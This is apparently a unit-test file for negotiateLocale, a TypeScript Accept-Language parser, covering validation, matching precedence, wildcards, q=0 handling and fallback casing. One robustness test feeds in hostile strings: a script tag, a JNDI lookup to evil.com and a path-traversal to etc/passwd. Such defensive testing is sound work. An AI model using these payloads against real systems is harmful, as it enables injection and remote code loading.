import { describe, expect, it } from 'vitest';

import { isErr, isOk, ValidationError } from '@krona/core';

import { negotiateLocale } from '../src/accept-language.js';
import * as apiIndex from '../src/index.js';

describe('negotiateLocale unit tests (FND-API-38)', () => {
  describe('Surface signature, exports, and Result contract', () => {
    it('is exported as a function from apps/api/src/accept-language.ts', () => {
      expect(typeof negotiateLocale).toBe('function');
    });

    it('is re-exported from apps/api/src/index.ts', () => {
      expect(typeof apiIndex.negotiateLocale).toBe('function');
      expect(apiIndex.negotiateLocale).toBe(negotiateLocale);
    });

    it('returns an Ok Result containing string when matching succeeds', () => {
      const result = negotiateLocale('en', {
        supported: ['en', 'ru'],
        fallback: 'ru',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(typeof result.value).toBe('string');
        expect(result.value).toBe('en');
      }
    });

    it('returns an Ok Result with fallback when header is absent', () => {
      const result = negotiateLocale(undefined, {
        supported: ['en', 'ru'],
        fallback: 'en',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('en');
      }
    });

    it('returns an Err Result with ValidationError for invalid options', () => {
      const result = negotiateLocale('en', {
        supported: [],
        fallback: 'en',
      });
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
        expect(result.error.code).toBe('VALIDATION_ERROR');
      }
    });
  });

  describe('Rule 1: supported validation (non-empty array)', () => {
    it('returns validation error when supported is an empty array', () => {
      const result = negotiateLocale('en', {
        supported: [],
        fallback: 'en',
      });
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
        expect(result.error.code).toBe('VALIDATION_ERROR');
        expect(result.error.details).toEqual({
          field: 'supported',
          reason: 'invalid_type',
        });
      }
    });

    it('returns validation error when supported is null', () => {
      const result = negotiateLocale('en', {
        supported: null as unknown as readonly string[],
        fallback: 'en',
      });
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
        expect(result.error.details).toEqual({
          field: 'supported',
          reason: 'invalid_type',
        });
      }
    });

    it('returns validation error when supported is undefined', () => {
      const result = negotiateLocale('en', {
        supported: undefined as unknown as readonly string[],
        fallback: 'en',
      });
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
        expect(result.error.details).toEqual({
          field: 'supported',
          reason: 'invalid_type',
        });
      }
    });

    it('returns validation error when supported is not an array (string, number, object)', () => {
      const invalidSupported = [
        'en',
        123,
        true,
        { 0: 'en', length: 1 },
      ];

      for (const val of invalidSupported) {
        const result = negotiateLocale('en', {
          supported: val as unknown as readonly string[],
          fallback: 'en',
        });
        expect(isErr(result), `expected ${JSON.stringify(val)} to fail validation`).toBe(true);
        if (!result.ok) {
          expect(result.error).toBeInstanceOf(ValidationError);
          expect(result.error.details).toEqual({
            field: 'supported',
            reason: 'invalid_type',
          });
        }
      }
    });

    it('prioritizes supported validation over fallback validation when supported is invalid', () => {
      const result = negotiateLocale('en', {
        supported: [] as readonly string[],
        fallback: 'non-existent',
      });
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error.details).toEqual({
          field: 'supported',
          reason: 'invalid_type',
        });
      }
    });
  });

  describe('Rule 2: fallback validation (must be in supported)', () => {
    it('returns validation error when fallback is not present in supported', () => {
      const result = negotiateLocale('en', {
        supported: ['en', 'ru'],
        fallback: 'fr',
      });
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
        expect(result.error.code).toBe('VALIDATION_ERROR');
        expect(result.error.details).toEqual({
          field: 'fallback',
          reason: 'value_not_allowed',
        });
      }
    });

    it('returns validation error when fallback is an empty string and not in supported', () => {
      const result = negotiateLocale('en', {
        supported: ['en', 'ru'],
        fallback: '',
      });
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
        expect(result.error.details).toEqual({
          field: 'fallback',
          reason: 'value_not_allowed',
        });
      }
    });

    it('returns validation error when fallback has different subtag not in supported', () => {
      const result = negotiateLocale('en', {
        supported: ['en-US'],
        fallback: 'en',
      });
      expect(isErr(result)).toBe(true);
      if (!result.ok) {
        expect(result.error).toBeInstanceOf(ValidationError);
        expect(result.error.details).toEqual({
          field: 'fallback',
          reason: 'value_not_allowed',
        });
      }
    });

    it('succeeds when fallback is present in supported list', () => {
      const result = negotiateLocale(undefined, {
        supported: ['en-US', 'ru-RU'],
        fallback: 'ru-RU',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('ru-RU');
      }
    });
  });

  describe('Rule 3: Case-insensitive matching and preserving spelling from supported', () => {
    it('returns supported spelling when header casing differs: EN-us vs en-US', () => {
      const result = negotiateLocale('EN-us', {
        supported: ['en-US'],
        fallback: 'en-US',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('en-US');
      }
    });

    it('returns supported uppercase spelling when header is lowercase: ru-ru vs RU-RU', () => {
      const result = negotiateLocale('ru-ru', {
        supported: ['RU-RU', 'en'],
        fallback: 'en',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('RU-RU');
      }
    });

    it('returns supported lowercase spelling when header is uppercase: RU vs ru', () => {
      const result = negotiateLocale('RU', {
        supported: ['ru', 'en'],
        fallback: 'en',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('ru');
      }
    });

    it('returns supported mixed casing for complex language tags: zh-hant-cn vs zh-Hant-CN', () => {
      const result = negotiateLocale('ZH-HANT-CN', {
        supported: ['zh-Hant-CN', 'en'],
        fallback: 'en',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('zh-Hant-CN');
      }
    });

    it('returns supported spelling for multiple languages in header with varying casing', () => {
      const result = negotiateLocale('DE-de;q=0.5, FR-ca;q=0.9', {
        supported: ['de-DE', 'fr-CA'],
        fallback: 'de-DE',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('fr-CA');
      }
    });
  });

  describe('Rule 4: Two types of match (exact vs primary subtag)', () => {
    it('matches exact tag without subtags', () => {
      const result = negotiateLocale('ru', {
        supported: ['en', 'ru'],
        fallback: 'en',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('ru');
      }
    });

    it('matches exact tag with regional subtags (case-insensitively)', () => {
      const result = negotiateLocale('en-GB', {
        supported: ['en-US', 'en-GB'],
        fallback: 'en-US',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('en-GB');
      }
    });

    it('matches when requested tag has subtag and supported has only primary (e.g. requested en-US matches supported en)', () => {
      const result = negotiateLocale('en-US', {
        supported: ['en', 'fr'],
        fallback: 'fr',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('en');
      }
    });

    it('matches when requested tag has only primary and supported has subtag (e.g. requested en matches supported en-US)', () => {
      const result = negotiateLocale('en', {
        supported: ['en-US', 'fr'],
        fallback: 'fr',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('en-US');
      }
    });

    it('matches primary subtag with different casing: requested RU-mo matches supported ru', () => {
      const result = negotiateLocale('RU-mo', {
        supported: ['ru', 'en'],
        fallback: 'en',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('ru');
      }
    });

    it('matches primary subtag: requested pt matches supported pt-BR', () => {
      const result = negotiateLocale('pt', {
        supported: ['pt-BR', 'en'],
        fallback: 'en',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('pt-BR');
      }
    });
  });

  describe('Rule 5: Precedence and tie-breaking order', () => {
    describe('Precedence 1: Higher q strictly wins over lower q regardless of match type', () => {
      it('chooses subtag match with higher q over exact match with lower q (specification example: en;q=0.9, fr-CA;q=0.8)', () => {
        const result = negotiateLocale('en;q=0.9, fr-CA;q=0.8', {
          supported: ['en-GB', 'fr-CA'],
          fallback: 'fr-CA',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('en-GB');
        }
      });

      it('chooses subtag match with q=1 over exact match with q=0.9', () => {
        const result = negotiateLocale('ru-RU, en;q=0.9', {
          supported: ['ru', 'en'],
          fallback: 'en',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          // ru-RU matches ru by subtag (q=1) > en exact match (q=0.9)
          expect(result.value).toBe('ru');
        }
      });

      it('chooses higher q when both are exact matches: de;q=0.7 vs it;q=0.9', () => {
        const result = negotiateLocale('de;q=0.7, it;q=0.9', {
          supported: ['de', 'it'],
          fallback: 'de',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('it');
        }
      });

      it('chooses higher q when both are subtag matches: en-US;q=0.6 vs fr-FR;q=0.8', () => {
        const result = negotiateLocale('en-US;q=0.6, fr-FR;q=0.8', {
          supported: ['en', 'fr'],
          fallback: 'en',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('fr');
        }
      });
    });

    describe('Precedence 2: At equal q, exact match strictly wins over subtag match', () => {
      it('chooses exact match over subtag match when both have same explicit q (en;q=0.9, fr-CA;q=0.9)', () => {
        const result = negotiateLocale('en;q=0.9, fr-CA;q=0.9', {
          supported: ['en-GB', 'fr-CA'],
          fallback: 'fr-CA',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('fr-CA');
        }
      });

      it('chooses exact match over subtag match at default q=1 even when subtag match appears first in header', () => {
        const result = negotiateLocale('en-US, ru', {
          supported: ['en', 'ru'],
          fallback: 'en',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          // en-US matches en by subtag; ru matches ru exactly. Both q=1. Exact match wins.
          expect(result.value).toBe('ru');
        }
      });

      it('chooses exact match over subtag match when requested is primary and supported has regional tag', () => {
        const result = negotiateLocale('en, en-GB', {
          supported: ['en-GB'],
          fallback: 'en-GB',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          // en-GB is exact match, en is subtag match. Exact wins.
          expect(result.value).toBe('en-GB');
        }
      });
    });

    describe('Precedence 3: At equal q and equal match type, earlier range in header wins', () => {
      it('chooses earlier range in header when both are exact matches with equal q', () => {
        const result = negotiateLocale('fr, en', {
          supported: ['en', 'fr'],
          fallback: 'en',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('fr');
        }
      });

      it('chooses earlier range in header with opposite order of supported', () => {
        const result = negotiateLocale('en, fr', {
          supported: ['fr', 'en'],
          fallback: 'fr',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('en');
        }
      });

      it('chooses earlier range in header with explicit equal q (both exact)', () => {
        const result = negotiateLocale('de;q=0.7, es;q=0.7', {
          supported: ['es', 'de'],
          fallback: 'es',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('de');
        }
      });

      it('chooses earlier range in header when both are subtag matches with equal q', () => {
        const result1 = negotiateLocale('en-US;q=0.8, fr-CA;q=0.8', {
          supported: ['fr', 'en'],
          fallback: 'fr',
        });
        expect(isOk(result1)).toBe(true);
        if (result1.ok) {
          expect(result1.value).toBe('en');
        }

        const result2 = negotiateLocale('fr-CA;q=0.8, en-US;q=0.8', {
          supported: ['fr', 'en'],
          fallback: 'en',
        });
        expect(isOk(result2)).toBe(true);
        if (result2.ok) {
          expect(result2.value).toBe('fr');
        }
      });
    });

    describe('Precedence 4: Tie-breaking by order in supported list', () => {
      it('breaks tie in favor of first in supported when single header range matches multiple supported by subtag', () => {
        const result1 = negotiateLocale('en', {
          supported: ['en-US', 'en-GB'],
          fallback: 'en-GB',
        });
        expect(isOk(result1)).toBe(true);
        if (result1.ok) {
          expect(result1.value).toBe('en-US');
        }

        const result2 = negotiateLocale('en', {
          supported: ['en-GB', 'en-US'],
          fallback: 'en-US',
        });
        expect(isOk(result2)).toBe(true);
        if (result2.ok) {
          expect(result2.value).toBe('en-GB');
        }
      });

      it('breaks tie in favor of first in supported for multi-regional support', () => {
        const result = negotiateLocale('es', {
          supported: ['es-MX', 'es-ES', 'es-AR'],
          fallback: 'es-ES',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('es-MX');
        }
      });
    });
  });

  describe('Rule 6: q=0 is explicit rejection and cannot be chosen directly or via wildcard', () => {
    it('does not select a language explicitly rejected with q=0, returning fallback instead', () => {
      const result = negotiateLocale('en;q=0', {
        supported: ['en', 'ru'],
        fallback: 'ru',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('ru');
      }
    });

    it('does not allow wildcard * to select a language rejected with q=0', () => {
      const result = negotiateLocale('en;q=0, *', {
        supported: ['en', 'fr'],
        fallback: 'en',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        // en is rejected with q=0; wildcard selects fr instead of en
        expect(result.value).toBe('fr');
      }
    });

    it('does not allow wildcard * to select language rejected by q=0 when * appears before q=0', () => {
      const result = negotiateLocale('*;q=0.9, en;q=0', {
        supported: ['en', 'de'],
        fallback: 'en',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        // en is rejected, so * must select de
        expect(result.value).toBe('de');
      }
    });

    it('rejects multiple languages with q=0 while wildcard selects first non-rejected supported', () => {
      const result = negotiateLocale('en;q=0, fr;q=0, *', {
        supported: ['en', 'fr', 'de', 'es'],
        fallback: 'es',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('de');
      }
    });

    it('returns fallback when all supported languages are rejected with q=0', () => {
      const result = negotiateLocale('en;q=0, ru;q=0, *', {
        supported: ['en', 'ru'],
        fallback: 'ru',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('ru');
      }
    });

    it('handles q=0 with varying decimal representations: q=0.0, q=0.00, q=0.000', () => {
      const variants = ['en;q=0.0, *', 'en;q=0.00, *', 'en;q=0.000, *'];
      for (const header of variants) {
        const result = negotiateLocale(header, {
          supported: ['en', 'it'],
          fallback: 'en',
        });
        expect(isOk(result), `expected "${header}" to reject en`).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('it');
        }
      }
    });

    it('does not choose subtag when specific subtag is rejected with q=0', () => {
      const result = negotiateLocale('en-US;q=0, en', {
        supported: ['en-US', 'fr'],
        fallback: 'fr',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        // en-US is rejected with q=0, fallback is returned
        expect(result.value).toBe('fr');
      }
    });

    it('returns fallback when wildcard itself has q=0 and no other languages match', () => {
      const result = negotiateLocale('*;q=0', {
        supported: ['en', 'ru'],
        fallback: 'ru',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('ru');
      }
    });
  });

  describe('Rule 7: Wildcard * behavior', () => {
    it('selects first supported language when header is standalone *', () => {
      const result1 = negotiateLocale('*', {
        supported: ['ru', 'en'],
        fallback: 'en',
      });
      expect(isOk(result1)).toBe(true);
      if (result1.ok) {
        expect(result1.value).toBe('ru');
      }

      const result2 = negotiateLocale('*', {
        supported: ['en', 'ru'],
        fallback: 'ru',
      });
      expect(isOk(result2)).toBe(true);
      if (result2.ok) {
        expect(result2.value).toBe('en');
      }
    });

    it('respects higher weight for specific language over wildcard (*;q=0.5, en;q=0.8)', () => {
      const result = negotiateLocale('*;q=0.5, en;q=0.8', {
        supported: ['ru', 'en'],
        fallback: 'ru',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('en');
      }
    });

    it('respects higher weight for wildcard over specific language (*;q=0.9, en;q=0.5)', () => {
      const result = negotiateLocale('*;q=0.9, en;q=0.5', {
        supported: ['ru', 'en'],
        fallback: 'ru',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        // * has higher weight -> selects first supported
        expect(result.value).toBe('ru');
      }
    });

    it('uses wildcard when specific language does not match supported list', () => {
      const result = negotiateLocale('ja;q=0.9, *;q=0.6', {
        supported: ['en', 'ru'],
        fallback: 'ru',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        // ja is not supported, wildcard selects first supported (en)
        expect(result.value).toBe('en');
      }
    });

    it('wildcard skips languages already rejected by q=0 and picks first eligible', () => {
      const result = negotiateLocale('ru;q=0, *', {
        supported: ['ru', 'en', 'de'],
        fallback: 'de',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('en');
      }
    });
  });

  describe('Rule 8: Missing, empty, or unmatchable header -> fallback (as Ok Result)', () => {
    it('returns fallback as ok when header is undefined', () => {
      const result = negotiateLocale(undefined, {
        supported: ['en', 'ru'],
        fallback: 'ru',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('ru');
      }
    });

    it('returns fallback as ok when header is empty string', () => {
      const result = negotiateLocale('', {
        supported: ['en', 'ru'],
        fallback: 'en',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('en');
      }
    });

    it('returns fallback as ok when header contains only whitespace', () => {
      const whitespaces = [' ', '   ', '\t', '\n', '  \t  \n  '];
      for (const val of whitespaces) {
        const result = negotiateLocale(val, {
          supported: ['en', 'ru'],
          fallback: 'ru',
        });
        expect(isOk(result), `expected whitespace "${val}" to yield fallback`).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('ru');
        }
      }
    });

    it('returns fallback as ok when none of requested languages are supported', () => {
      const result = negotiateLocale('ja, zh;q=0.9, ko;q=0.8', {
        supported: ['en', 'ru'],
        fallback: 'ru',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('ru');
      }
    });

    it('returns fallback as ok when header has only invalid or broken segments', () => {
      const brokenHeaders = [',', ',,,', ' ; q=0.5 ', ';;;'];
      for (const header of brokenHeaders) {
        const result = negotiateLocale(header, {
          supported: ['en', 'ru'],
          fallback: 'en',
        });
        expect(isOk(result), `expected "${header}" to yield fallback`).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('en');
        }
      }
    });
  });

  describe('Adversarial inputs, purity, and stability', () => {
    it('handles extra whitespace around tags and parameters gracefully', () => {
      const result = negotiateLocale('   en-US   ;   q = 0.8  ,   ru ; q = 0.95   ', {
        supported: ['en-US', 'ru'],
        fallback: 'en-US',
      });
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('ru');
      }
    });

    it('does not mutate the options object or supported array', () => {
      const supported = Object.freeze(['en-US', 'ru-RU']);
      const options = Object.freeze({
        supported,
        fallback: 'en-US',
      });

      expect(() => {
        negotiateLocale('ru-ru', options);
      }).not.toThrow();

      const result = negotiateLocale('ru-ru', options);
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toBe('ru-RU');
      }
      expect(supported).toEqual(['en-US', 'ru-RU']);
    });

    it('is purely functional and idempotent across repeated calls', () => {
      const options = {
        supported: ['en', 'ru', 'fr'],
        fallback: 'en',
      };
      const header = 'fr;q=0.8, ru;q=0.9, en;q=0.5';

      const res1 = negotiateLocale(header, options);
      const res2 = negotiateLocale(header, options);

      expect(res1).toEqual(res2);
    });

    it('never throws on unexpected adversarial inputs', () => {
      const adversarial = [
        '<script>alert(1)</script>',
        '${jndi:ldap://evil.com}',
        '..\\..\\etc\\passwd',
        'en;' + ';'.repeat(50),
        ','.repeat(200),
      ];

      for (const header of adversarial) {
        expect(() => {
          negotiateLocale(header, {
            supported: ['en', 'ru'],
            fallback: 'en',
          });
        }).not.toThrow();
      }
    });
  });

  describe('FND-API-39: Accept-Language single parse and fallback casing', () => {
    describe('Fallback casing normalization', () => {
      it('returns supported spelling when fallback has different casing (header undefined)', () => {
        const result = negotiateLocale(undefined, {
          supported: ['ru-RU', 'en-US'],
          fallback: 'ru-ru',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('ru-RU');
        }
      });

      it('returns supported spelling when fallback has different casing (header unmatchable)', () => {
        const result = negotiateLocale('fr', {
          supported: ['en-US', 'de-DE'],
          fallback: 'EN-us',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('en-US');
        }
      });

      it('returns supported spelling when fallback has different casing for simple tag', () => {
        const result = negotiateLocale('ja', {
          supported: ['ru', 'en'],
          fallback: 'RU',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('ru');
        }
      });

      it('returns supported spelling when fallback has complex tag with mixed casing', () => {
        const result = negotiateLocale('de', {
          supported: ['zh-Hant-CN', 'en'],
          fallback: 'ZH-hant-cn',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('zh-Hant-CN');
        }
      });
    });

    describe('Same language appearing multiple times with different weights', () => {
      it('selects language based on its highest weight when it appears multiple times', () => {
        // en appears with q=0.3 and q=0.9; de has q=0.7. en should win because 0.9 > 0.7.
        const result = negotiateLocale('en;q=0.3, de;q=0.7, en;q=0.9', {
          supported: ['en', 'de'],
          fallback: 'de',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('en');
        }
      });

      it('selects competing language when duplicate language weights are both lower', () => {
        // en appears with q=0.2 and q=0.5; de has q=0.8. de should win.
        const result = negotiateLocale('en;q=0.2, de;q=0.8, en;q=0.5', {
          supported: ['en', 'de'],
          fallback: 'en',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('de');
        }
      });

      it('handles duplicate tags when one has default q=1 and another has explicit lower q', () => {
        const result = negotiateLocale('fr;q=0.5, fr', {
          supported: ['fr', 'en'],
          fallback: 'en',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('fr');
        }
      });

      it('handles duplicate language with earlier lower q and later higher q in direct competition', () => {
        const result = negotiateLocale('en;q=0.6, ru;q=0.8, en;q=0.9', {
          supported: ['en', 'ru'],
          fallback: 'ru',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('en');
        }
      });
    });

    describe('Header containing only entries with q=0 returns fallback', () => {
      it('returns fallback when single language is rejected with q=0', () => {
        const result = negotiateLocale('en;q=0', {
          supported: ['en', 'ru'],
          fallback: 'ru',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('ru');
        }
      });

      it('returns fallback when multiple languages are all rejected with q=0', () => {
        const result = negotiateLocale('en;q=0, ru;q=0, de;q=0.0', {
          supported: ['en', 'ru', 'de'],
          fallback: 'de',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('de');
        }
      });

      it('returns fallback in supported casing when all entries have q=0 and fallback casing differs', () => {
        const result = negotiateLocale('en;q=0, ru;q=0.000', {
          supported: ['EN-US', 'RU-RU'],
          fallback: 'en-us',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('EN-US');
        }
      });

      it('returns fallback when wildcard and specific language both have q=0', () => {
        const result = negotiateLocale('en;q=0, *;q=0', {
          supported: ['en', 'ru'],
          fallback: 'ru',
        });
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toBe('ru');
        }
      });
    });
  });
});

